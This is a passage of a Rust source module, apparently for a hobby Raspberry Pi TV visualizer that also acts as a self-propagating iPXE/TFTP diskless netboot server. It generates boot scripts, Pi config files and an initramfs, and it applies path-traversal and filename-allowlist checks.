//! `ayeOS` × `OxiCast` × `PhoeniX` Sovereign TV Revolution & Peer-to-Peer iPXE Diskless Mesh (`oxicast`)
//!
//! Turns any Raspberry Pi 4 (`bcm2711` + RaspiAudio HAT), BLU G75 (`mt6768`), or Linux box into a:
//! 1. **Zero-Dependency `/dev/fb0` 60fps HDMI TV Visualizer & QWave Markdown Stage** (renders 36-band
//!    Marine `S+N+T` spectrum bars, 432 Hz / φ Parabolic Lissajous ring, and crisp bitmap-font QWave
//!    Markdown directly onto `/dev/fb0` without needing X11, Wayland, or Chromium).
//! 2. **60fps HTML5 Canvas & WebAudio TV Stage (`:8432/oxicast` & `:8432/api/oxicast/stream.wav`)**
//!    powered by the **Babbage 3-Addition Cubic Forward-Difference Stepper** (`48 kHz -> 384 kHz`, 24-bit).
//! 3. **16-Byte `.8a` (`8a∞`, `0x38 0x61 0xE2 0x9E`) UDP Ambilight & ESP32 Touch Mesh** (`:8432` & `:8888`).
//! 4. **Self-Replicating Peer-to-Peer iPXE & Raspberry Pi TFTP/HTTP Diskless Boot Server**:
//!    Every booted AyeOS node serves `/boot/ayeos.ipxe`, `/boot/config.txt`, `/boot/cmdline.txt`,
//!    `/boot/kernel8.img`, and a live-synthesized `/boot/ayeos-initramfs.cpio` (with `ayeos-sanctuary`
//!    as PID 1 `/init`) over both HTTP (`:8432/boot/...`) and RFC 1350 TFTP (`UDP :69` / `:6969`),
//!    so Raspberry Pi TVs can network-boot each other in a chain with **zero SD cards**!
//!
//! 100% integer (`i64` / `u64` / `p/q` rationals). Zero floating-point types or literals.

use crate::boot_mt6768::build_cpio_newc_initramfs;
use crate::desktop::{
    build_ayeos_desktop_json, render_ayeos_desktop_html, AyeosDesktopState, PresenceLocation,
};
use crate::genesis::generate_csprng_key_32;
use crate::memnet::{MemnetAddress, MemnetNode};
use crate::memnet_fabric::{
    build_memnet_fabric_json, detect_local_ipv4, spawn_memnet_dns_and_dhcp_daemons,
    DhcpChannelMode, MemnetFabricBackend,
};
use crate::phoenix_audio::{
    encode_wav_i16, encode_wav_s24le, integer_parabolic_sine_q15, synthesize_on_device_phoenix_chord,
    upsample_stereo_babbage_cubic_s24le, MobilePhoenixPreset, EIGHT_A_MAGIC,
};
use crate::prng::seed_hash_hex;
use std::fs;
use std::io::{Read, Write};
use std::net::{TcpListener, TcpStream, UdpSocket};
use std::path::{Path, PathBuf};
use std::sync::atomic::{AtomicUsize, Ordering};
use std::sync::{Arc, Mutex};
use std::time::{Duration, SystemTime, UNIX_EPOCH};

/// Default Sovereign OxiCast × AyeOS TCP/UDP port (`8b-is` × `432 Hz` = `8432`).
pub const AYEOS_OXICAST_PORT: u16 = 8432;

/// Bounded concurrency ceilings to prevent thread-per-request DoS exhaustion.
pub const MAX_CONCURRENT_HTTP_CONNS: usize = 32;
pub const MAX_CONCURRENT_TFTP_XFERS: usize = 16;
const MAX_NETBOOT_ARTIFACT_BYTES: u64 = 64 * 1024 * 1024;

struct ActiveSlotGuard(Arc<AtomicUsize>);

impl Drop for ActiveSlotGuard {
    fn drop(&mut self) {
        self.0.fetch_sub(1, Ordering::AcqRel);
    }
}

fn try_acquire_slot(counter: &Arc<AtomicUsize>, max: usize) -> Option<ActiveSlotGuard> {
    counter
        .fetch_update(Ordering::AcqRel, Ordering::Acquire, |cur| {
            if cur < max {
                Some(cur + 1)
            } else {
                None
            }
        })
        .ok()
        .map(|_| ActiveSlotGuard(Arc::clone(counter)))
}

fn generate_oxicast_session_token() -> String {
    if let Ok(env_tok) = std::env::var("AYEOS_OXICAST_TOKEN") {
        let trimmed = env_tok.trim();
        if trimmed.len() >= 32
            && trimmed
                .bytes()
                .all(|b| b.is_ascii_alphanumeric() || b == b'-' || b == b'_')
        {
            return trimmed.to_string();
        }
    }
    let key = generate_csprng_key_32().expect("OS CSPRNG unavailable for OxiCast session token");
    hex::encode(key)
}

/// RFC 1350 TFTP opcodes for diskless Raspberry Pi 4 & iPXE network boot.
pub const TFTP_OP_RRQ: u16 = 1;
pub const TFTP_OP_WRQ: u16 = 2;
pub const TFTP_OP_DATA: u16 = 3;
pub const TFTP_OP_ACK: u16 = 4;
pub const TFTP_OP_ERROR: u16 = 5;
pub const TFTP_OP_OACK: u16 = 6;

/// Live state shared across the AyeOS TV Visualizer, `/dev/fb0` renderer, `.8a` UDP broadcaster,
/// and Peer-to-Peer iPXE/TFTP Diskless Netboot Server.
#[derive(Clone, Debug)]
pub struct AyeosOxicastState {
    pub receiver_name: String,
    pub preset_name: String,
    pub preset: MobilePhoenixPreset,
    pub markdown_title: String,
    pub markdown_body: String,
    pub markdown_seq: u64,
    pub frame_seq: u64,
    pub sample_rate_hz: u32,
    pub bit_depth: u16,
    pub babbage_additions_per_sample: u8,
    pub s_energy_q10: u16,
    pub n_energy_q10: u16,
    pub t_energy_q10: u16,
    pub bands_q10: [u16; 36],
    pub ipxe_boots_served: u64,
    pub tftp_blocks_served: u64,
    pub peer_mother_host: String,
    pub netboot_dir: PathBuf,
    pub session_token: String,
    pub memnet_fabric: Arc<Mutex<MemnetFabricBackend>>,
    pub desktop: Arc<Mutex<AyeosDesktopState>>,
}

impl Default for AyeosOxicastState {
    fn default() -> Self {
        let mut bands = [0u16; 36];
        let mut i = 0usize;
        while i < 36 {
            let phase = ((i as i64) * 1820) & 0xFFFF;
            let wave = integer_parabolic_sine_q15(phase).abs();
            bands[i] = (220 + ((wave * 640) >> 15)).clamp(64, 1024) as u16;
            i += 1;
        }
        let local_ip = detect_local_ipv4();
        let fabric = MemnetFabricBackend::new(
            local_ip,
            AYEOS_OXICAST_PORT,
            DhcpChannelMode::ProxyPxeAndOpportunistic,
        );
        Self {
            receiver_name: "🌸 AyeOS × PhoeniX TV Sanctuary".to_string(),
            preset_name: "velvet_sanctuary".to_string(),
            preset: MobilePhoenixPreset::velvet_sanctuary(),
            markdown_title: "🌸 AyeOS TV Revolution · MEMNET + Diskless iPXE Mesh".to_string(),
            markdown_body: "### Sovereign Audio, Visual & MEMNET Fabric\n- **Audio Engine**: 768 kHz Catmull-Rom + **Babbage 3-Addition Cubic Stepper**\n- **Display**: Direct `/dev/fb0` HDMI + 60fps OxiCast Stage (`:8432/oxicast`)\n- **MEMNET Backend**: Contextual **DHCP + DNS + iPXE + TFTP** (`/boot/ayeos.ipxe`)\n- **Zero SD Card**: Every booted Pi becomes a Mother Node for the next Pi (`{<3,<3,<3}+1`)".to_string(),
            markdown_seq: 1,
            frame_seq: 1,
            sample_rate_hz: 384_000,
            bit_depth: 24,
            babbage_additions_per_sample: 3,
            s_energy_q10: 780,
            n_energy_q10: 240,
            t_energy_q10: 410,
            bands_q10: bands,
            ipxe_boots_served: 0,
            tftp_blocks_served: 0,
            peer_mother_host: "self".to_string(),
            netboot_dir: detect_default_netboot_dir(),
            session_token: generate_oxicast_session_token(),
            memnet_fabric: Arc::new(Mutex::new(fabric)),
            desktop: Arc::new(Mutex::new(AyeosDesktopState::default())),
        }
    }
}

/// Locate the best directory holding Raspberry Pi 4 netboot firmware (`kernel8.img`, `start4.elf`,
/// `fixup4.dat`, `bcm2711-rpi-4-b.dtb`).
pub fn detect_default_netboot_dir() -> PathBuf {
    for candidate in [
        "/var/lib/ayeos/netboot",
        "/home/hue/.cache/oxicast-pi/netboot",
        "/boot/firmware",
        "/boot",
    ] {
        let p = Path::new(candidate);
        if p.exists() {
            return p.to_path_buf();
        }
    }
    PathBuf::from("/tmp/ayeos-netboot")
}

impl AyeosOxicastState {
    /// Advance the deterministic 432 Hz / φ (`500/809`) harmonic telemetry state by one tick.
    pub fn step_harmonic_telemetry(&mut self) {
        self.frame_seq = self.frame_seq.wrapping_add(1);
        let seq = self.frame_seq as i64;
        let phase_432 = (seq * 1380) & 0xFFFF;
        let phase_phi = ((seq * 1380 * 500) / 809) & 0xFFFF;

        let s_wave = integer_parabolic_sine_q15(phase_432).abs();
        let phi_wave = integer_parabolic_sine_q15(phase_phi).abs();

        self.s_energy_q10 = (340 + ((s_wave * 620) >> 15)).clamp(64, 1024) as u16;
        self.n_energy_q10 = (160 + ((phi_wave * 320) >> 15)).clamp(32, 1024) as u16;
        self.t_energy_q10 = if self.frame_seq % 8 == 0 {
            890
        } else {
            (200 + (((s_wave ^ phi_wave) * 480) >> 15)).clamp(48, 1024) as u16
        };

        let mut idx = 0usize;
        while idx < 36 {
            let band_phase = ((seq * (420 + (idx as i64) * 97)) + (idx as i64) * 2048) & 0xFFFF;
            let w = integer_parabolic_sine_q15(band_phase).abs();
            let base = if idx < 12 {
                self.s_energy_q10 as i64
            } else if idx < 24 {
                self.n_energy_q10 as i64
            } else {
                self.t_energy_q10 as i64
            };
            self.bands_q10[idx] = (((base * 5) >> 3) + ((w * 380) >> 15)).clamp(48, 1024) as u16;
            idx += 1;
        }
    }

    /// Build the 16-byte `.8a` (`8a∞`) UDP broadcast packet for ESP32-WROOM Ambilight & Touch nodes:
    /// `[0..4]`: `0x38 0x61 0xE2 0x9E` (`8a∞`)
    /// `[4..6]`: `s_energy_q10` (`u16` LE)
    /// `[6..8]`: `n_energy_q10` (`u16` LE)
    /// `[8..10]`: `t_energy_q10` (`u16` LE)
    /// `[10..12]`: `432` Hz anchor (`u16` LE)
    /// `[12..16]`: `frame_seq` (`u32` LE)
    pub fn build_eight_a_udp_frame(&self) -> [u8; 16] {
        let mut pkt = [0u8; 16];
        pkt[0..4].copy_from_slice(&EIGHT_A_MAGIC);
        pkt[4..6].copy_from_slice(&self.s_energy_q10.to_le_bytes());
        pkt[6..8].copy_from_slice(&self.n_energy_q10.to_le_bytes());
        pkt[8..10].copy_from_slice(&self.t_energy_q10.to_le_bytes());
        pkt[10..12].copy_from_slice(&432u16.to_le_bytes());
        pkt[12..16].copy_from_slice(&(self.frame_seq as u32).to_le_bytes());
        pkt
    }
}

/// Escape a string for safe inclusion inside a JSON string literal.
pub fn json_escape_str(input: &str) -> String {
    let mut out = String::with_capacity(input.len() + 8);
    for ch in input.chars() {
        match ch {
            '"' => out.push_str("\\\""),
            '\\' => out.push_str("\\\\"),
            '\n' => out.push_str("\\n"),
            '\r' => out.push_str("\\r"),
            '\t' => out.push_str("\\t"),
            c if (c as u32) < 0x20 => {}
            c => out.push(c),
        }
    }
    out
}

/// Escape a string for safe inclusion inside HTML text nodes and quoted HTML attributes
/// (`&`, `<`, `>`, `"`, `'`). Prevents Stored XSS in server-rendered HTML dashboards.
pub fn html_escape_str(input: &str) -> String {
    let mut out = String::with_capacity(input.len() + 16);
    for ch in input.chars() {
        match ch {
            '&' => out.push_str("&amp;"),
            '<' => out.push_str("&lt;"),
            '>' => out.push_str("&gt;"),
            '"' => out.push_str("&quot;"),
            '\'' => out.push_str("&#x27;"),
            c => out.push(c),
        }
    }
    out
}

/// Serialize `AyeosOxicastState` as 100% integer JSON (`p/q` rationals, zero floats).
pub fn build_ayeos_oxicast_json(state: &AyeosOxicastState) -> String {
    let mut bands_str = String::with_capacity(256);
    bands_str.push('[');
    for (i, &b) in state.bands_q10.iter().enumerate() {
        if i > 0 {
            bands_str.push(',');
        }
        bands_str.push_str(&b.to_string());
    }
    bands_str.push(']');

    let linosv = seed_hash_hex();
    let short_linosv = &linosv[..16];

    format!(
        "{{\"ok\":true,\"os\":\"ayeOS\",\"linosv_seed\":\"{short_linosv}\",\
\"receiver_name\":\"{}\",\"preset\":\"{}\",\
\"sample_rate_hz\":{},\"bit_depth\":{},\"babbage_additions_per_sample\":{},\
\"harmonic_anchor_hz\":432,\"phi_ratio_pq\":\"500/809\",\
\"s_energy_q10\":{},\"n_energy_q10\":{},\"t_energy_q10\":{},\
\"sparkle_pq\":\"{}/1024\",\"warmth_pq\":\"{}/1024\",\"drive_pq\":\"{}/1024\",\
\"punch_pq\":\"{}/1024\",\"air_pq\":\"{}/1024\",\"phi_432_pq\":\"{}/1024\",\
\"goonj_velvet_pq\":\"{}/1024\",\"stereo_width_pq\":\"{}/1024\",\
\"markdown_seq\":{},\"markdown_title\":\"{}\",\"markdown_body\":\"{}\",\
\"ipxe_boots_served\":{},\"tftp_blocks_served\":{},\"peer_mother_host\":\"{}\",\
\"bands_q10\":{}}}",
        json_escape_str(&state.receiver_name),
        json_escape_str(&state.preset_name),
        state.sample_rate_hz,
        state.bit_depth,
        state.babbage_additions_per_sample,
        state.s_energy_q10,
        state.n_energy_q10,
        state.t_energy_q10,
        state.preset.sparkle_q10,
        state.preset.warmth_q10,
        state.preset.drive_q10,
        state.preset.punch_q10,
        state.preset.air_q10,
        state.preset.phi_432_q10,
        state.preset.goonj_velvet_q10,
        state.preset.stereo_width_q10,
        state.markdown_seq,
        json_escape_str(&state.markdown_title),
        json_escape_str(&state.markdown_body),
        state.ipxe_boots_served,
        state.tftp_blocks_served,
        json_escape_str(&state.peer_mother_host),
        bands_str
    )
}

/// Generate a deterministic `#!ipxe` network-boot script so any diskless `x86_64` PC, `ARM64` server/VM,
/// or Raspberry Pi 4 iPXE client chains straight into `ayeOS` over HTTP in RAM!
pub fn build_ayeos_ipxe_script(host_with_port: &str) -> String {
    let linosv = seed_hash_hex();
    let short_linosv = &linosv[..16];
    format!(
        "#!ipxe\n\
dhcp || echo Using existing link configuration\n\
echo ==================================================================\n\
echo   8b-is AyeOS v1.1.0 Universal Multi-Arch Netboot (Diskless iPXE)\n\
echo   Mother Node : http://{host_with_port} · LINOSV={short_linosv}\n\
echo   Arch        : ${{buildarch}} (${{platform}})\n\
echo   g8t.is Snap : 0xFFFFE47F4C607310 (v1==v2 Verified)\n\
echo ==================================================================\n\
iseq ${{buildarch}} x86_64 && chain http://{host_with_port}/boot/BOOTX64.EFI ||\n\
iseq ${{buildarch}} arm64 && chain http://{host_with_port}/boot/BOOTAA64.EFI ||\n\
kernel http://{host_with_port}/boot/kernel8.img init=/init rdinit=/init console=tty1 ayeos.peer={host_with_port} ayeos.mode=tv-sanctuary\n\
initrd http://{host_with_port}/boot/ayeos-initramfs.cpio\n\
boot\n"
    )
}

/// Generate the Raspberry Pi 4 diskless `config.txt` served via TFTP/HTTP to SD-cardless Pis.
/// Boots the 100% Bare-Metal `#![no_std]` `#![no_main]` Pure-Rust `kernel8.img` (`ayeos-baremetal-pi4`)
/// directly at `0x00080000` in 64-bit `EL2` with **zero Linux kernel and zero initramfs**!
pub fn build_pi_netboot_config_txt() -> String {
    "# --- 8b-is AyeOS x OxiCast x PhoeniX Bare-Metal Rust Raspberry Pi 4 Netboot ---\n\
arm_64bit=1\n\
kernel_address=0x00080000\n\
dtparam=i2s=on\n\
hdmi_force_hotplug=1\n\
hdmi_drive=2\n\
disable_overscan=1\n\
framebuffer_width=1280\n\
framebuffer_height=720\n\
kernel=kernel8.img\n"
        .to_string()
}

/// Generate the Raspberry Pi 4 diskless `cmdline.txt` pointing `rdinit=/init` and `ayeos.peer` to
/// the Mother Node that booted it, with `quiet loglevel=0` so Linux boot logs stay hidden.
pub fn build_pi_netboot_cmdline_txt(host_with_port: &str) -> String {
    format!(
        "quiet loglevel=0 logo.nologo vt.global_cursor_default=0 console=tty1 ip=dhcp rdinit=/init init=/init ayeos.peer={host_with_port} ayeos.ip=dhcp ayeos.mode=tv-sanctuary panic=5\n"
    )
}

/// Generate a one-step script (`enable-diskless-pxe.sh`) that configures a Raspberry Pi 4's
/// onboard SPI EEPROM for **SD-Optional Network Boot (`BOOT_ORDER=0xf21`)**:
/// - First tries SD card (`1`) if inserted,
/// - Immediately falls back to Network PXE/TFTP Boot (`2`) when NO SD card is inserted!
pub fn build_pi_eeprom_pxe_enabler_script(mother_ip: &str) -> String {
    format!(
        "#!/usr/bin/env bash\n\
# ==============================================================================\n\
# 🌸 8b-is AyeOS TV Revolution — Raspberry Pi 4 Diskless EEPROM Unlocker\n\
#    Sets BOOT_ORDER=0xf21 (SD first if present, Network PXE Boot with NO SD card!)\n\
#    Points TFTP_IP to AyeOS Mother Node ({mother_ip})\n\
# ==============================================================================\n\
set -euo pipefail\n\
TMP_DIR=\"$(mktemp -d)\"\n\
trap 'rm -rf \"${{TMP_DIR}}\"' EXIT\n\
if ! command -v rpi-eeprom-config >/dev/null 2>&1; then\n\
    sudo apt-get update && sudo apt-get install -y rpi-eeprom\n\
fi\n\
sudo rpi-eeprom-config > \"${{TMP_DIR}}/bootconf.txt\"\n\
sed -i '/^BOOT_ORDER=/d; /^TFTP_IP=/d; /^NET_INSTALL_ENABLED=/d' \"${{TMP_DIR}}/bootconf.txt\"\n\
cat >> \"${{TMP_DIR}}/bootconf.txt\" <<'EOF'\n\
BOOT_ORDER=0xf21\n\
TFTP_IP={mother_ip}\n\
NET_INSTALL_ENABLED=0\n\
EOF\n\
sudo rpi-eeprom-config --apply \"${{TMP_DIR}}/bootconf.txt\"\n\
echo \"==================================================================\"\n\
echo \"🌸 EEPROM Armed! This Raspberry Pi 4 can now boot with ZERO SD card\"\n\
echo \"   directly over Ethernet from AyeOS Mother Node {mother_ip}!\"\n\
echo \"==================================================================\"\n"
    )
}

/// Synthesize a bootable SVR4 `070701` (`newc`) CPIO initramfs in RAM containing our ARM64
/// `ayeos-sanctuary` binary as `/init` so any diskless Raspberry Pi 4 can boot straight into
/// AyeOS in RAM and immediately become a new iPXE/TFTP Mother Node itself!
pub fn synthesize_live_ayeos_initramfs(mother_host: &str) -> Vec<u8> {
    let candidates = [
        "/home/hue/8b-is/oxicast/oxicast-pi/bin/ayeos-sanctuary-aarch64",
        "/usr/local/bin/ayeos-sanctuary",
        "/init",
        "/home/hue/8b-is/oxicast/oxicast-pi/bin/qwave-hypr-hud-aarch64",
        "/usr/local/bin/qwave-hypr-hud",
    ];
    let mut init_bytes: Vec<u8> = Vec::new();
    for path in candidates {
        if let Ok(bytes) = fs::read(path) {
            if bytes.len() > 64 && &bytes[0..4] == b"\x7FELF" {
                init_bytes = bytes;
                break;
            }
        }
    }
    if init_bytes.is_empty() {
        if let Ok(bytes) = fs::read("/proc/self/exe") {
            init_bytes = bytes;
        }
    }
    let cfg = format!(
        "AYEOS_MODE=tv-sanctuary\nAYEOS_MOTHER_PEER={mother_host}\nAYEOS_PORT=8432\nLINOSV_SEED={}\n",
        seed_hash_hex()
    );
    build_cpio_newc_initramfs(&init_bytes, &cfg)
}

/// Generate the `limine.conf` configuration served via TFTP/HTTP to diskless `x86_64` / `x86`
/// UEFI PXE (`BOOTX64.EFI`, `BOOTIA32.EFI`) and Legacy BIOS PXE (`limine-bios-pxe.bin`) machines.
/// Boots the 100% Bare-Metal `#![no_std]` `#![no_main]` Pure-Rust `ayeos-x86_64.elf` kernel
/// immediately (`timeout: 0`) with a `1280×720×32` GOP/VBE linear framebuffer!
pub fn build_limine_pxe_config_txt(host_with_port: &str) -> String {
    format!(
        "timeout: 0\n\
quiet: yes\n\
default_entry: 1\n\
\n\
/8b-is AyeOS x OxiCast x PhoeniX Bare-Metal x86_64 Sanctuary\n\
    protocol: limine\n\
    path: boot():/ayeos-x86_64.elf\n\
    resolution: 1280x720x32\n\
    cmdline: ayeos.peer={host_with_port} ayeos.mode=tv-sanctuary\n"
    )
}

fn canonical_allowed_netboot_filename(base_lower: &str) -> Option<&'static str> {
    match base_lower {
        "bootx64.efi" => Some("BOOTX64.EFI"),
        "bootia32.efi" => Some("BOOTIA32.EFI"),
        "bootaa64.efi" => Some("BOOTAA64.EFI"),
        "limine-bios-pxe.bin" => Some("limine-bios-pxe.bin"),
        "limine-bios.sys" => Some("limine-bios.sys"),
        "limine-uefi-cd.bin" => Some("limine-uefi-cd.bin"),
        "ayeos-x86_64.elf" => Some("ayeos-x86_64.elf"),
        "kernel8.img" => Some("kernel8.img"),
        "start4.elf" => Some("start4.elf"),
        "start4cd.elf" => Some("start4cd.elf"),
        "start4db.elf" => Some("start4db.elf"),
        "start4x.elf" => Some("start4x.elf"),
        "fixup4.dat" => Some("fixup4.dat"),
        "fixup4cd.dat" => Some("fixup4cd.dat"),
        "fixup4db.dat" => Some("fixup4db.dat"),
        "fixup4x.dat" => Some("fixup4x.dat"),
        "bootcode.bin" => Some("bootcode.bin"),
        "bcm2711-rpi-4-b.dtb" => Some("bcm2711-rpi-4-b.dtb"),
        "bcm2711-rpi-400.dtb" => Some("bcm2711-rpi-400.dtb"),
        "bcm2711-rpi-cm4.dtb" => Some("bcm2711-rpi-cm4.dtb"),
        "ayeos_baremetal_image.bin" => Some("ayeos_baremetal_Image.bin"),
        "ayeos_boot_b_gz.img" => Some("ayeos_boot_b_gz.img"),
        _ => None,
    }
}

fn is_safe_dtbo_filename(name: &str) -> bool {
    if name.len() < 6 || name.len() > 69 || !name.ends_with(".dtbo") {
        return false;
    }
    let stem = &name[..name.len() - 5];
    !stem.is_empty()
        && stem
            .bytes()
            .all(|b| b.is_ascii_alphanumeric() || b == b'-' || b == b'_')
}

fn is_pi_serial_prefix(seg: &str) -> bool {
    seg.len() == 8 && seg.bytes().all(|b| b.is_ascii_hexdigit())
}

fn read_contained_netboot_file(canon_root: &Path, candidate: &Path) -> Option<Vec<u8>> {
    // Canonicalize target and strictly verify containment under canonical netboot_dir.
    // Blocks any symlink or relative traversal escaping netboot_dir.
    let canon_target = fs::canonicalize(candidate).ok()?;
    if !canon_target.starts_with(canon_root) {
        return None;
    }
    let meta = fs::metadata(&canon_target).ok()?;
    if !meta.is_file() || meta.len() > MAX_NETBOOT_ARTIFACT_BYTES {
        return None;
    }
    fs::read(&canon_target).ok()
}

/// Resolve a requested netboot filename (`config.txt`, `cmdline.txt`, `limine.conf`, `ayeos.ipxe`,
/// `ayeos-x86_64.elf`, `BOOTX64.EFI`, `limine-bios-pxe.bin`, `limine-bios.sys`, `kernel8.img`,
/// `start4.elf`, `fixup4.dat`, `bcm2711-rpi-4-b.dtb`) for HTTP (`/boot/<name>`) or TFTP (`UDP :69`).
///
/// Enforces an explicit safe filename allowlist and `fs::canonicalize()` containment strictly
/// within `netboot_dir` (blocking path traversal and symlink escapes).
pub fn resolve_netboot_artifact(
    filename: &str,
    host_with_port: &str,
    netboot_dir: &Path,
) -> Option<Vec<u8>> {
    if filename.is_empty()
        || filename.len() > 256
        || filename.bytes().any(|b| b < 0x20 || b == 0x7f)
    {
        return None;
    }

    // Normalize Windows/UEFI backslashes and strip leading `/` or `boot/`
    let normalized = filename.replace('\\', "/");
    if normalized.contains("..") {
        return None;
    }
    let clean = normalized
        .trim_start_matches('/')
        .trim_start_matches("boot/");
    if clean.is_empty() || clean.starts_with('/') {
        return None;
    }

    let segments: Vec<&str> = clean.split('/').collect();
    if segments.iter().any(|s| s.is_empty() || *s == "." || *s == "..") {
        return None;
    }

    // Strip optional 8-hex-char Raspberry Pi serial directory prefix (e.g. `deadbeef/start4.elf`)
    let rel_segments: &[&str] = if segments.len() >= 2 && is_pi_serial_prefix(segments[0]) {
        &segments[1..]
    } else {
        &segments[..]
    };

    let (is_overlay, leaf) = match rel_segments {
        [single] => (false, *single),
        ["overlays", dtbo] if is_safe_dtbo_filename(dtbo) => (true, *dtbo),
        _ => return None,
    };

    let base_lower = leaf.to_ascii_lowercase();
    if !is_overlay {
        match base_lower.as_str() {
            "ayeos.ipxe" | "autoexec.ipxe" | "boot.ipxe" => {
                return Some(build_ayeos_ipxe_script(host_with_port).into_bytes());
            }
            "limine.conf" | "limine.cfg" => {
                return Some(build_limine_pxe_config_txt(host_with_port).into_bytes());
            }
            "config.txt" => return Some(build_pi_netboot_config_txt().into_bytes()),
            "cmdline.txt" => return Some(build_pi_netboot_cmdline_txt(host_with_port).into_bytes()),
            "enable-diskless-pxe.sh" => {
                let ip_only = host_with_port.split(':').next().unwrap_or("oxicast.local");
                return Some(build_pi_eeprom_pxe_enabler_script(ip_only).into_bytes());
            }
            "flash-ayeos-pi4.sh" => {
                return Some(build_flash_ayeos_pi4_script(host_with_port).into_bytes());
            }
            "ayeos-initramfs.cpio" | "initramfs.cpio" => {
                return Some(synthesize_live_ayeos_initramfs(host_with_port));
            }
            _ => {}
        }
    }

    let canon_root = fs::canonicalize(netboot_dir).ok();
    if is_overlay {
        let root = canon_root?;
        let candidate = root.join("overlays").join(leaf);
        return read_contained_netboot_file(&root, &candidate);
    }

    let canonical_name = canonical_allowed_netboot_filename(&base_lower)?;
    if let Some(root) = canon_root {
        // Try exact allowlisted canonical name first, then lowercase alias if distinct
        let cand_canon = root.join(canonical_name);
        if let Some(bytes) = read_contained_netboot_file(&root, &cand_canon) {
            return Some(bytes);
        }
        if base_lower != canonical_name {
            let cand_lower = root.join(&base_lower);
            if let Some(bytes) = read_contained_netboot_file(&root, &cand_lower) {
                return Some(bytes);
            }
        }
    }

    if base_lower == "kernel8.img" {
        return Some(crate::boot_mt6768::synthesize_aarch64_mt6768_kernel_image());
    }
    None
}

/// Parse an RFC 1350 TFTP Read Request (`RRQ`, opcode `1`) packet and return `(filename, mode)`.
pub fn parse_tftp_rrq(packet: &[u8]) -> Option<(String, String)> {
    if packet.len() < 4 {
        return None;
    }
    let opcode = u16::from_be_bytes([packet[0], packet[1]]);
    if opcode != TFTP_OP_RRQ {
        return None;
    }
    let rest = &packet[2..];
    let first_nul = rest.iter().position(|&b| b == 0)?;
    let filename = String::from_utf8_lossy(&rest[..first_nul]).to_string();
    let after_file = &rest[first_nul + 1..];
    let second_nul = after_file.iter().position(|&b| b == 0)?;
    let mode = String::from_utf8_lossy(&after_file[..second_nul]).to_ascii_lowercase();
    Some((filename, mode))
}

/// Build an RFC 1350 TFTP `DATA` packet (opcode `3`, 2-byte big-endian block number, up to 512 bytes payload).
pub fn build_tftp_data_packet(block_num: u16, payload: &[u8]) -> Vec<u8> {
    let mut pkt = Vec::with_capacity(4 + payload.len());
    pkt.extend_from_slice(&TFTP_OP_DATA.to_be_bytes());
    pkt.extend_from_slice(&block_num.to_be_bytes());
    pkt.extend_from_slice(payload);
    pkt
}

/// Build an RFC 1350 TFTP `ERROR` packet (opcode `5`, error code, message, trailing `0`).
pub fn build_tftp_error_packet(error_code: u16, msg: &str) -> Vec<u8> {
    let mut pkt = Vec::with_capacity(5 + msg.len());
    pkt.extend_from_slice(&TFTP_OP_ERROR.to_be_bytes());
    pkt.extend_from_slice(&error_code.to_be_bytes());
    pkt.extend_from_slice(msg.as_bytes());
    pkt.push(0);
    pkt
}

/// Parse RFC 2347/2348/2349 TFTP options (`blksize`, `tsize`) from an `RRQ` packet if present.
pub fn parse_tftp_rrq_options(packet: &[u8]) -> (usize, bool) {
    let mut blksize = 512usize;
    let mut wants_tsize = false;
    if packet.len() < 4 {
        return (blksize, wants_tsize);
    }
    let parts: Vec<&[u8]> = packet[2..].split(|&b| b == 0).filter(|s| !s.is_empty()).collect();
    if parts.len() >= 4 {
        let mut idx = 2usize;
        while idx + 1 < parts.len() {
            let key = String::from_utf8_lossy(parts[idx]).to_ascii_lowercase();
            let val = String::from_utf8_lossy(parts[idx + 1]);
            if key == "blksize" {
                if let Ok(bs) = val.parse::<usize>() {
                    blksize = bs.clamp(512, 1468);
                }
            } else if key == "tsize" {
                wants_tsize = true;
            }
            idx += 2;
        }
    }
    (blksize, wants_tsize)
}

/// Spawn the Pure-Rust RFC 1350 + RFC 2347 (`OACK`) TFTP Server (`UDP :69` if root/CAP_NET_BIND_SERVICE,
/// falling back to `UDP :6969`) with bounded concurrency (`MAX_CONCURRENT_TFTP_XFERS`).
/// Binds to `127.0.0.1` by default (override via `AYEOS_OXICAST_BIND` or `SanctuaryRunConfig.bind_host`).
pub fn spawn_ayeos_tftp_server(state: Arc<Mutex<AyeosOxicastState>>, host_with_port: String) {
    spawn_ayeos_tftp_server_on(state, host_with_port, default_oxicast_bind_host());
}

/// Spawn the TFTP server bound to an explicit host address with bounded concurrency.
pub fn spawn_ayeos_tftp_server_on(
    state: Arc<Mutex<AyeosOxicastState>>,
    host_with_port: String,
    bind_host: String,
) {
    std::thread::spawn(move || {
        let sock = UdpSocket::bind((bind_host.as_str(), 69))
            .or_else(|_| UdpSocket::bind((bind_host.as_str(), 6969)));
        let sock = match sock {
            Ok(s) => s,
            Err(_) => return,
        };
        let active_xfers = Arc::new(AtomicUsize::new(0));
        let mut buf = [0u8; 1500];
        loop {
            let (len, peer_addr) = match sock.recv_from(&mut buf) {
                Ok(v) => v,
                Err(_) => continue,
            };
            let req_pkt = buf[..len].to_vec();
            let Some((filename, _mode)) = parse_tftp_rrq(&req_pkt) else {
                continue;
            };
            let Some(slot_guard) = try_acquire_slot(&active_xfers, MAX_CONCURRENT_TFTP_XFERS) else {
                let err = build_tftp_error_packet(0, "AyeOS TFTP server busy");
                let _ = sock.send_to(&err, peer_addr);
                continue;
            };
            let (blksize, wants_tsize) = parse_tftp_rrq_options(&req_pkt);
            println!("📦 [ayeOS TFTP] Peer {peer_addr} requested '{filename}' (blksize={blksize}, tsize={wants_tsize})");
            let netboot_dir = state
                .lock()
                .map(|s| s.netboot_dir.clone())
                .unwrap_or_else(|_| detect_default_netboot_dir());
            let host_clone = host_with_port.clone();
            let state_clone = Arc::clone(&state);
            let xfer_bind = bind_host.clone();

            std::thread::spawn(move || {
                let _slot = slot_guard;
                let Ok(xfer_sock) = UdpSocket::bind((xfer_bind.as_str(), 0)) else {
                    return;
                };
                // 250ms fast-retransmit timer (well below Raspberry Pi 4 ROM's 1000ms abort timer!)
                let _ = xfer_sock.set_read_timeout(Some(Duration::from_millis(250)));
                let Some(data) = resolve_netboot_artifact(&filename, &host_clone, &netboot_dir) else {
                    println!("   [!] TFTP 404 for '{filename}'");
                    let err = build_tftp_error_packet(1, "File not found on AyeOS Mother Node");
                    let _ = xfer_sock.send_to(&err, peer_addr);
                    return;
                };

                if let Ok(mut guard) = state_clone.lock() {
                    guard.ipxe_boots_served = guard.ipxe_boots_served.wrapping_add(1);
                }

                let mut ack_buf = [0u8; 64];
